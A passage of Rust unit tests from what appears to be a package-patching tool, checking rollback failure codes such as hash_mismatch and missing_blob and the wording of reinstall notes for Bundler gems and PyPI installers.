        assert_eq!(v["summary"]["failed"], 0);
        assert_eq!(v["error"]["code"], "patch_not_found");
        assert_eq!(v["error"]["message"], "nope");
    }

    #[test]
    fn failure_codes_follow_the_blocking_file() {
        assert_eq!(
            rollback_failure_code(&failed_rb("pkg:npm/x@1")),
            "hash_mismatch"
        );
        let mut r = failed_rb("pkg:npm/x@1");
        r.files_verified[0].status = VerifyRollbackStatus::MissingBlob;
        assert_eq!(rollback_failure_code(&r), "missing_blob");
        r.files_verified[0].status = VerifyRollbackStatus::NotFound;
        assert_eq!(rollback_failure_code(&r), "file_not_found");
        r.files_verified.clear();
        assert_eq!(rollback_failure_code(&r), "rollback_failed");
    }

    /// #2086: next to a gem the unwind left on its patched build, the note
    /// must not imply that the next `bundle install` replaces it.
    #[test]
    fn reinstall_note_defers_to_the_gem_warning() {
        let advised =
            ReinstallAdvised::of(["cleanup_failed", "upstream_gem_stale_install"].into_iter());
        assert_eq!(
            advised,
            ReinstallAdvised {
                gem: true,
                ..Default::default()
            }
        );
        assert_eq!(
            format_reinstall_note(1, false, advised),
            "Note: 1 unwired package keeps its patched bytes in installed trees until the \
             next package-manager install (Bundler: `bundle install` keeps an installed gem; \
             see the gem warning for what to run)."
        );
        // The scan direction's warning is not an unwind's.
        assert!(!gem_reinstall_advised(
            [
                "redirect_gem_stale_install",
                "upstream_gem_install_refreshed"
            ]
            .into_iter()
        ));
    }

    /// #477: next to a PyPI reinstall advisory the note must not imply
    /// that the next sync refreshes the copy.
    #[test]
    fn reinstall_note_defers_to_the_pypi_advisory() {
        let note = format_reinstall_note(
            1,
            false,
            ReinstallAdvised {
                pypi: true,
                ..Default::default()
            },
        );
        assert!(
            note.contains("(pip, PDM, uv and Pipenv keep a same-version install through a plain install or sync")
                && note.contains("pypi_reinstall_required"),
            "{note}"
        );
        assert!(crate::commands::pypi_reinstall::advised(
            ["vendor_pypi_reinstall_required"].into_iter()
        ));
        assert!(crate::commands::pypi_reinstall::advised(
            ["redirect_pypi_reinstall_required"].into_iter()
        ));
    }
}
